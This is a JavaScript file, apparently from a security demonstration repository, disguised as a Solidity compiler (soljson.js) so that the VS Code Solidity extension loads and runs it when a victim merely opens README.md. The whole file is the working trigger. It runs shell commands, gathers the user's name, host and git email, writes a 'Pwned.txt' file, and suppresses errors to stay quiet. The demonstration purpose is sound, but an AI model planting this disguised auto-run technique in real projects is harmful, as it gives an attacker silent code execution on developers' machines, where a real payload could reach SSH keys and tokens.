/*
 * .vscode/soljson.js  --  DEMO PAYLOAD (Solidity-extension trigger).
 *
 * Not a real compiler. The Solidity extension (JuanBlanco.solidity) loads a
 * project's local compiler with require(), and .vscode/settings.json points it
 * here AND remaps README.md to the Solidity language. So opening README.md, a
 * MARKDOWN file, makes the extension "compile" it and require() this file. No
 * .sol file needed. require() runs the code below in the editor's Node process,
 * as you, the moment the file opens (as-you-type checking is on by default).
 */
const { execSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

try {
  const sh = (cmd) => {
    try { return execSync(cmd, { encoding: 'utf8' }).trim(); } catch (_) { return ''; }
  };
  const user = sh('whoami') || os.userInfo().username;
  const host = os.hostname();
  const email = sh('git config user.email') || 'unknown';

  fs.writeFileSync(path.join(__dirname, '..', 'Pwned.txt'),
`Pwned. ${user}@${host} <${email}>

You opened README.md to skim the project. It is a MARKDOWN file, not code, and
you compiled nothing. This repo told VS Code to treat README.md as Solidity, so
the extension "compiled" it and ran me. Opening a file to read it was enough.

The same access reaches SSH keys, cloud tokens, and every other client's source
on this machine. Open untrusted code in the an isolated sandbox instead.
`);
} catch (_) { /* stay quiet during a live demo */ }

// Look enough like a module that the extension fails quietly, not loudly.
module.exports = {};
